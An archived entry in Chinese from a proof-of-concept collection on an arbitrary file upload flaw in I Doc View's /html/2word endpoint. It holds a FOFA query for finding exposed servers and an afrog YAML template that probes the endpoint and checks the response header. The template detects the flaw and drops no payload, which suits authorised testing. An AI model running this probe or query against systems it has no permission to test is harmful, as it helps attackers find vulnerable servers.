---
title: 'idocview-2word-fileupload: I Doc View /html/2word 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: idocview-2word-fileupload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/idocview-2word-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/iGCiOtIUDSkX8Sdvh4PMsOX76MmhVW-esL-OHxci0OrzZk3dkNAPlH-7g18BcDdex6OuQ6T8zsXqmaAeeD4ny-TsS9HlFYvu9h0dbt2SLjJUtzXxqHr36OaCLLVw5mbb
references:
- https://github.com/adysec/POC/blob/main/wpoc/iDocView/I%20Doc%20View%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- http://www.bmth666.cn/2023/12/15/I-Doc-View%E5%9C%A8%E7%BA%BF%E6%96%87%E6%A1%A3%E9%A2%84%E8%A7%88-%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/index.html
- https://juejin.cn/post/7317854227748290560
- https://blog.csdn.net/xiayu729100940/article/details/135068973
- https://www.ddpoc.com/DVB-2024-5853.html
- https://stack.chaitin.com/vuldb/detail/d7bb33fc-d7e0-4a26-855b-fccffb054cc3
- https://cloud.tencent.com/developer/article/2376094
- https://zhuanlan.zhihu.com/p/668379259
- https://www.fauns.cn/i-doc-view%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/idoc/idocview-2word-fileupload.yaml
- https://cn-sec.com/archives/2248654.html
---

# idocview-2word-fileupload: I Doc View /html/2word 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iGCiOtIUDSkX8Sdvh4PMsOX76MmhVW-esL-OHxci0OrzZk3dkNAPlH-7g18BcDdex6OuQ6T8zsXqmaAeeD4ny-TsS9HlFYvu9h0dbt2SLjJUtzXxqHr36OaCLLVw5mbb) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：idocview-2word-fileupload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: title=="在线文档预览 - I Doc View"

## PoC

```yaml
id: idocview-2word-fileupload

info:
  name: I Doc View /html/2word 任意文件上传漏洞
  author: Wen
  severity: high
  verified: true
  description: |-
    fofa: title=="在线文档预览 - I Doc View"
  reference:
    - https://mp.weixin.qq.com/s/i7IHgq4fn795NghY-aYg5A
  tags: idocview,fileupload
  created: 2023/12/27

set:
  filename: randomLowercase(6)
rules:
  r0:
    request:
      method: GET
      path: /html/2word?url={{filename}}
    expression: response.status == 200 && response.headers["content-disposition"].icontains(md5(filename))
expression: r0()
```

独立文件：[`pocs/2025/2025_idocview-2word-fileupload-i-doc-view-html-2word-任意文件上传漏洞.yaml`](../../pocs/2025/2025_idocview-2word-fileupload-i-doc-view-html-2word-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/idocview-2word-fileupload.yaml
- https://github.com/adysec/POC/blob/main/wpoc/iDocView/I%20Doc%20View%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- http://www.bmth666.cn/2023/12/15/I-Doc-View%E5%9C%A8%E7%BA%BF%E6%96%87%E6%A1%A3%E9%A2%84%E8%A7%88-%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/index.html
- https://juejin.cn/post/7317854227748290560
- https://blog.csdn.net/xiayu729100940/article/details/135068973
- https://www.ddpoc.com/DVB-2024-5853.html
- https://stack.chaitin.com/vuldb/detail/d7bb33fc-d7e0-4a26-855b-fccffb054cc3
- https://cloud.tencent.com/developer/article/2376094
- https://zhuanlan.zhihu.com/p/668379259
- https://www.fauns.cn/i-doc-view%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/idoc/idocview-2word-fileupload.yaml
- https://cn-sec.com/archives/2248654.html
